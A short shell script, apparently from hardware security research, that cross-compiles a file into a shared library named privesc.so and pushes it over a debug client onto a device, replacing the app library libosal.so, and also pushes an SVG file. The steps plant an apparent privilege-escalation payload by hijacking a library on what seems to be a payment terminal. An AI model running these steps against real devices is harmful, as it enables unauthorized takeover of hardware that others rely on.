rm privesc.so

arm-none-eabi-gcc -shared -fPIC -I /usr/arm-linux-gnueabi/include/  -o privesc.so fbtest.c -nostartfiles -static 

python3 /home/prolin-xcb-client/client.py ACM0 push privesc.so /data/app/MAINAPP/lib/libosal.so
python3 /home/prolin-xcb-client/client.py ACM0 push room.svg /data/app/MAINAPP/room.svg
